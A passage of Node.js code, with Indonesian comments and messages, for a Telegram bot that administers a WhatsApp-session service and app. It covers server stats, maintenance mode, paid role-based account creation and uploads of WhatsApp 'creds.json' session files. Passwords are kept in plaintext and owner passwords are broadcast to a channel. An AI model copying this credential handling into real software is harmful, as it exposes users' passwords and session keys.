    const memArrayBuffers = (mem.arrayBuffers / 1024 / 1024).toFixed(2);
    const cpuUsage = (process.cpuUsage().user / 1000000).toFixed(2);
    const cpuPercent = (cpuUsage / (os.cpus().length || 1)).toFixed(2);
    let diskUsed = '0G', diskTotal = '0G', diskAvail = '0G', diskPercent = '0%';
    try {
      const disk = execSync('df -h / | tail -1').toString().trim().split(/\s+/);
      diskUsed = disk[2] || '0G';
      diskTotal = disk[1] || '0G';
      diskAvail = disk[3] || '0G';
      diskPercent = disk[4] || '0%';
    } catch (e) {}
    const now = new Date();
    const dateStr = now.toLocaleDateString('id-ID', { weekday: 'long', day: 'numeric', month: 'long', year: 'numeric' });
    const timeStr = now.toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    const statsMsg = `
<b>🟢 KING BLACK PHANTOM SERVER STATUS</b>

<b>⏱ Network & Uptime</b>
├ Ping    : 8ms 🟢 Excellent
├ Status  : Online
└ Uptime  : ${uptimeStr}

<b>👤 User Statistics</b>
├ Total Users : ${totalUsers}
├ 👑 Owner    : ${roles.owner}
├ 🛡️ Admin    : ${roles.admin}
├ ⭐ VIP      : ${roles.vip}
├ 💎 Reseller : ${roles.reseller}
└ 🧑‍💻 Member  : ${roles.member}

<b>📱 WhatsApp Session</b>
├ 💬 Messenger      : ${messCount}
├ 💼 Business       : ${bizCount}
└ ☎️ Active Numbers : ${activeSessions}

<b>🧠 CPU Load (Process)</b>
├ 🟢 [██░░░░░░░░░░░░░] ${cpuPercent}%
└ Usage : ${cpuPercent}%

<b>💾 Memory (Process)</b>
├ 🔴 [██████████████░] ${(mem.heapUsed / mem.heapTotal * 100).toFixed(2)}%
├ RSS          : ${memRss} MiB
├ Heap Used    : ${memHeapUsed} MiB
├ Heap Total   : ${memHeapTotal} MiB
├ External     : ${memExternal} MiB
└ ArrayBuffers : ${memArrayBuffers} MiB

<b>📊 Network (Process)</b>
├ Total Received : 2.6 MB
└ Total Sent     : 122.56 MB

<b>🖥 System Information</b>
├ OS       : ${os.type()} (${os.release()})
├ Hostname : ${os.hostname()}
├ Node.js  : ${process.version}
└ PID      : ${process.pid}

<b>📀 Disk Storage</b>
└ Used: ${diskUsed} / Total: ${diskTotal} (Avail: ${diskAvail} | ${diskPercent})

<b>🤖 Bot Info</b>
├ Name     : King BLACK PHANTOM
├ Username : @blackphantommm_bot
├ Time     : ${timeStr} WIB
└ Date     : ${dateStr}

🛡️ Secured by  BLACK PHANTOM-Secure
  `;
    await bot.sendMessage(chatId, statsMsg, { parse_mode: 'HTML' });
  } catch (err) {
    console.error('[STATS ERROR]', err.stack);
    try {
      await bot.sendMessage(chatId, '❌ Terjadi kesalahan saat mengambil stats. Silakan coba lagi.', { parse_mode: '' });
    } catch (e) {}
  }
});

// ============================================================
// COMMAND /clear (semua owner)
// ============================================================
bot.onText(/^\/clear$/, async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const config = loadTelegramConfig();
  if (userId !== MASTER_OWNER_ID && !config.ownerList.includes(userId)) {
    return bot.sendMessage(chatId, "❌ Hanya owner yang bisa menggunakan perintah ini.");
  }
  try {
    if (!fs.existsSync(SESSION_PATH)) return bot.sendMessage(chatId, "⚠️ Folder tidak ditemukan.");
    let deletedCount = 0;
    const userFolders = fs.readdirSync(SESSION_PATH);
    for (const userFolder of userFolders) {
      const userPath = path.join(SESSION_PATH, userFolder);
      if (!fs.lstatSync(userPath).isDirectory()) continue;
      const hasJson = fs.readdirSync(userPath).some(f => f.endsWith(".json"));
      if (!hasJson) { fs.rmSync(userPath, { recursive: true, force: true }); deletedCount++; }
    }
    bot.sendMessage(chatId, `🗑️ Purged ${deletedCount} empty sessions.`);
  } catch (err) { bot.sendMessage(chatId, "⚠️ Error."); }
});

// ============================================================
// ============================================================
// COMMAND /maintenance (hanya MASTER OWNER)
// Toggle maintenance mode ON/OFF untuk blokir akses APK
// ============================================================
bot.onText(/^\/maintenance(?:\s+(.+))?$/i, async (msg, match) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;

  if (userId !== MASTER_OWNER_ID) {
    const config = loadTelegramConfig();
    if (!config.ownerList.includes(userId)) {
      return bot.sendMessage(chatId, "❌ Hanya owner yang bisa menggunakan perintah ini.");
    }
  }

  const customMsg = match && match[1] ? match[1].trim() : null;

  // Toggle mode
  maintenanceMode = !maintenanceMode;

  if (maintenanceMode) {
    if (customMsg) maintenanceMessage = customMsg;
    else maintenanceMessage = "⚠️ Aplikasi sedang dalam maintenance. Silakan tunggu beberapa saat.";
  }

  const statusEmoji = maintenanceMode ? "🔴" : "🟢";
  const statusText = maintenanceMode ? "AKTIF" : "NONAKTIF";

  const notifMsg = `
${statusEmoji} <b>MAINTENANCE MODE ${statusText}</b>
━━━━━━━━━━━━━━━━━━━━
❍ Status   : ${maintenanceMode ? "ON 🔴" : "OFF 🟢"}
❍ Pesan    : ${maintenanceMessage}
❍ Diatur   : @${msg.from.username || msg.from.first_name}
━━━━━━━━━━━━━━━━━━━━
${maintenanceMode
  ? "🚫 APK sekarang TIDAK BISA digunakan oleh user."
  : "✅ APK kembali NORMAL dan bisa digunakan."}

💡 Tip: /maintenance [pesan kustom]
   Contoh: /maintenance Server sedang update, tunggu 10 menit.
  `.trim();

  await bot.sendMessage(chatId, notifMsg, { parse_mode: "HTML" });

  // Broadcast ke channel juga
  try {
    await bot.sendMessage(CHANNEL_ID, notifMsg, { parse_mode: "HTML" });
  } catch (e) {}
});

// COMMAND /restart (semua owner)
// ============================================================
bot.onText(/^\/restart$/, async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const config = loadTelegramConfig();
  if (userId !== MASTER_OWNER_ID && !config.ownerList.includes(userId)) {
    return bot.sendMessage(chatId, "❌ Hanya owner yang bisa merestart server.");
  }
  bot.sendMessage(chatId, "⚙️ <b>SERVER REBOOT</b>...", { parse_mode: "HTML" });
  setTimeout(() => process.exit(0), 2000);
});

// ============================================================
// CALLBACK QUERY HANDLERS (untuk menu inline)
// ============================================================
bot.on("callback_query", async (query) => {
  const id = query.from.id;
  const data = query.data;
  const config = loadTelegramConfig();
  const isMasterOwner = (id === MASTER_OWNER_ID);
  const isOwner = isMasterOwner || config.ownerList.includes(id);
  const isUser = config.userList.includes(id) || isOwner;

  if (!isUser) {
    return bot.answerCallbackQuery(query.id, { text: "Tidak diizinkan." });
  }

  const askUserPassDays = (role) => {
    bot.sendMessage(id, `Masukkan data untuk <b>${role}</b>:\nFormat: <code>username|password|durasi_hari</code>`, { parse_mode: "HTML" });
    bot.once("message", msg => {
      const [username, password, day] = msg.text.split("|");
      if (!username || !password || !day) {
        return bot.sendMessage(id, "❌ Format salah. Gunakan: <code>username|password|durasi_hari</code>", { parse_mode: "HTML" });
      }
      const db = loadDatabase();
      if (db.find(u => u.username === username)) {
        return bot.sendMessage(id, "❌ Username sudah ada!");
      }
      const expired = new Date();
      expired.setDate(expired.getDate() + parseInt(day));
      
      // ✅ TAMBAHKAN UID
      const newUser = { 
        username, 
        password, 
        role: role, 
        expiredDate: expired.toISOString().split("T")[0],
        uid: crypto.randomBytes(16).toString('hex'), // <--- BARIS PENTING
        createdBy: msg.from.username || msg.from.first_name || 'User', // <--- BARIS PENTING
        createdAt: new Date().toISOString() // <--- BARIS PENTING
      };
      
      db.push(newUser);
      saveDatabase(db);
      
      // Notifikasi ke grup
      let notifMsg = `✅ <b>Akun Baru Dibuat</b>\nUsername: ${username}\nDurasi: ${day} Hari\nRole: ${role}`;
      if (role === 'owner') {
        notifMsg += `\nPassword: ${password}`;
      }
      notifMsg += `\nDibuat Oleh: @${msg.from.username || 'User'}\nUID: ${newUser.uid}`;
      sendNotificationToChannel(notifMsg);
      
      bot.sendMessage(id, `✅ Akun <b>${role}</b> berhasil dibuat:\n👤 Username: ${username}\n🔐 Password: ${password}\n📅 Expired: ${newUser.expiredDate}\n🆔 UID: ${newUser.uid}`, { parse_mode: "HTML" });
    });
  };

  switch (data) {
    case "create_member":
      askUserPassDays("member");
      break;
    case "create_reseller":
      askUserPassDays("reseller");
      break;
    case "create_owner":
      if (!isOwner) {
        return bot.sendMessage(id, "❌ Hanya owner yang bisa membuat akun owner.");
      }
      askUserPassDays("owner");
      break;
    case "create_vip":
      askUserPassDays("vip");
      break;
    case "create_admin":
      if (!isOwner) {
        return bot.sendMessage(id, "❌ Hanya owner yang bisa membuat akun admin.");
      }
      askUserPassDays("admin");
      break;

    case "set_expire":
      bot.sendMessage(id, "Masukkan: <code>username|tambah_hari</code>", { parse_mode: "HTML" });
      bot.once("message", msg => {
        const [username, addDays] = msg.text.split("|");
        if (!username || !addDays) return bot.sendMessage(id, "❌ Format: <code>username|tambah_hari</code>", { parse_mode: "HTML" });
        const db = loadDatabase();
        const user = db.find(u => u.username === username);
        if (!user) return bot.sendMessage(id, "❌ User tidak ditemukan.");
        const config2 = loadTelegramConfig();
        const isOwner2 = config2.ownerList.includes(id);
        if (!isOwner2 && user.role !== "member") {
          return bot.sendMessage(id, "❌ Kamu hanya bisa memperpanjang akun dengan role 'member'.");
        }
        const current = new Date(user.expiredDate);
        current.setDate(current.getDate() + parseInt(addDays));
        user.expiredDate = current.toISOString().split("T")[0];
        saveDatabase(db);
        bot.sendMessage(id, `✅ Masa aktif diperbarui untuk <b>${username}</b> ke <b>${user.expiredDate}</b>`, { parse_mode: "HTML" });
      });
      break;

    case "list_user":
      if (!isOwner) return bot.sendMessage(id, "❌ Hanya owner yang bisa melihat daftar user.");
      const db = loadDatabase();
      const users = db.map(u => 
        `👤 ${u.username} | 🎯 ${u.role || 'member'} | ⏳ ${u.expiredDate} | 🆔 ${u.uid || 'N/A'}`
      ).join("\n");
      bot.sendMessage(id, `📋 <b>Daftar Pengguna:</b>\n${users}`, { parse_mode: "HTML" });
      break;

    case "create_custom":
      if (!isOwner) return bot.sendMessage(id, "❌ Hanya owner yang bisa membuat custom user.");
      bot.sendMessage(id, "Masukkan: <code>username|password|role|durasi_hari</code>\nRole yang tersedia: <code>owner, admin, vip, reseller, member</code>", { parse_mode: "HTML" });
      bot.once("message", msg => {
        const [username, password, role, day] = msg.text.split("|");
        if (!username || !password || !role || !day) {
          return bot.sendMessage(id, "❌ Format: <code>username|password|role|durasi_hari</code>", { parse_mode: "HTML" });
        }
        const db = loadDatabase();
        if (db.find(u => u.username === username)) return bot.sendMessage(id, "❌ Username sudah ada!");
        const expired = new Date();
        expired.setDate(expired.getDate() + parseInt(day));
        
        // ✅ TAMBAHKAN UID
        const newUser = { 
          username, 
          password, 
          role, 
          expiredDate: expired.toISOString().split("T")[0],
          uid: crypto.randomBytes(16).toString('hex'), // <--- BARIS PENTING
          createdBy: msg.from.username || msg.from.first_name || 'User', // <--- BARIS PENTING
          createdAt: new Date().toISOString() // <--- BARIS PENTING
        };
        
        db.push(newUser);
        saveDatabase(db);
        let notifMsg = `✅ <b>Akun Baru Dibuat</b>\nUsername: ${username}\nDurasi: ${day} Hari\nRole: ${role}`;
        if (role === 'owner') {
          notifMsg += `\nPassword: ${password}`;
        }
        notifMsg += `\nDibuat Oleh: @${msg.from.username || 'User'}\nUID: ${newUser.uid}`;
        sendNotificationToChannel(notifMsg);
        bot.sendMessage(id, `✅ Akun <b>${role}</b> berhasil dibuat:\n👤 Username: ${username}\n🔐 Password: ${password}\n📅 Expired: ${newUser.expiredDate}\n🆔 UID: ${newUser.uid}`, { parse_mode: "HTML" });
      });
      break;

    case "delete_user":
      if (!isOwner) return bot.sendMessage(id, "❌ Hanya owner yang bisa menghapus user.");
      bot.sendMessage(id, "Masukkan username yang akan dihapus:");
      bot.once("message", msg => {
        const db = loadDatabase();
        const index = db.findIndex(u => u.username === msg.text);
        if (index === -1) return bot.sendMessage(id, "❌ User tidak ditemukan.");
        const deleted = db.splice(index, 1)[0];
        saveDatabase(db);
        // Notifikasi ke grup
        const notifMsg = `🗑️ <b>Akun Dihapus</b>\nUsername: ${deleted.username}\nRole: ${deleted.role || 'member'}\nUID: ${deleted.uid || 'N/A'}\nDihapus Oleh: @${msg.from.username || 'User'}`;
        sendNotificationToChannel(notifMsg);
        bot.sendMessage(id, `🗑️ User ${deleted.username} berhasil dihapus.`);
      });
      break;

    case "toggle_maintenance":
      if (!isOwner) return bot.sendMessage(id, "❌ Hanya owner yang bisa toggle maintenance.");
      maintenanceMode = !maintenanceMode;
      if (!maintenanceMode) maintenanceMessage = "⚠️ Aplikasi sedang dalam maintenance. Silakan tunggu beberapa saat.";
      {
        const st = maintenanceMode ? "🔴 AKTIF" : "🟢 NONAKTIF";
        const infoMsg = `🔧 <b>Maintenance Mode ${st}</b>\n\nAPK sekarang ${maintenanceMode ? "TIDAK BISA digunakan." : "kembali NORMAL."}`;
        bot.sendMessage(id, infoMsg, { parse_mode: "HTML" });
        try { bot.sendMessage(CHANNEL_ID, infoMsg, { parse_mode: "HTML" }); } catch(e) {}
      }
      break;

    default:
      bot.answerCallbackQuery(query.id, { text: "Menu tidak dikenal." });
  }
});

// ============================================================
// HANDLER DOCUMENT (upload creds.json)
// ============================================================
bot.on('message', async (msg) => {
  const chatId = msg.chat.id;
  if (msg.document) {
    const fileName = msg.document.file_name || '';
    if (!fileName.endsWith('.json')) return;
    try {
      const file = await bot.getFile(msg.document.file_id);
      const fileUrl = `https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`;
      const buffer = await downloadToBuffer(fileUrl);
      const jsonData = JSON.parse(buffer.toString());
      if (!isValidBaileysCreds(jsonData)) return bot.sendMessage(chatId, '❌ File tersebut bukan `creds.json` valid.');
      const userFolder = path.join(__dirname, 'permenmd');
      if (!fs.existsSync(userFolder)) fs.mkdirSync(userFolder, { recursive: true });
      let finalName = fileName;
      const savePath = path.join(userFolder, finalName);
      if (fs.existsSync(savePath)) { const base = path.basename(fileName, '.json'); finalName = `${base}-${Date.now()}.json`; }
      fs.writeFileSync(path.join(userFolder, finalName), JSON.stringify(jsonData));
      bot.sendMessage(chatId, `✅ File disimpan sebagai ${finalName}.`);
    } catch (err) { console.error(err); bot.sendMessage(chatId, '⚠️ Terjadi kesalahan.'); }
  }
});

// ============================================================
// FUNGSI NOTIFIKASI KE GRUP (CHANNEL_ID sudah di atas)
// ============================================================
async function sendNotificationToChannel(message) {
  try {
    await bot.sendMessage(CHANNEL_ID, message, { parse_mode: 'HTML' });
  } catch (err) {
    console.error("[NOTIF ERROR]", err.message);
  }
}

// ============================================================
// STARTUP
// ============================================================
setTimeout(() => {
  console.log('✅ Bot Telegram siap.');

  // Auto-ensure MASTER_OWNER_ID selalu ada di ownerList & userList
  try {
    const cfg = loadTelegramConfig();
    let changed = false;
    if (!cfg.ownerList.includes(MASTER_OWNER_ID)) {
      cfg.ownerList.push(MASTER_OWNER_ID);
      changed = true;
      console.log('[STARTUP] MASTER_OWNER_ID ditambahkan ke ownerList');
    }
    if (!cfg.userList.includes(MASTER_OWNER_ID)) {
      cfg.userList.push(MASTER_OWNER_ID);
      changed = true;
    }
    if (changed) saveTelegramConfig(cfg);
  } catch(e) {
    console.error('[STARTUP] Gagal sync ownerList:', e.message);
  }

  sendOnlineNotification();
}, 5000);

function scheduleAutoClean() {
  const now = new Date();
  const nextMidnight = new Date();
  nextMidnight.setUTCHours(17, 0, 0, 0);
  if (now >= nextMidnight) nextMidnight.setUTCDate(nextMidnight.getUTCDate() + 1);
  const delay = nextMidnight - now;
  setTimeout(() => { hapusIsiUserLogs(); setInterval(hapusIsiUserLogs, 24 * 60 * 60 * 1000); }, delay);
}

// ===== Start Express Server =====
app.listen(PORT, () => {
  console.log(`🚀 Server aktif di http://localhost:${PORT}`);
  startVipSessions();
  startUserSessions();

  console.log(`[AUTO REFRESH] Diatur setiap 30 menit sekali.`);
  setInterval(autoRefresh, THIRTY_MINUTES);
  console.log(`[AUTOCLEAN LOGS] Diatur setiap jam 12 malam WIB.`);
  scheduleAutoClean();
});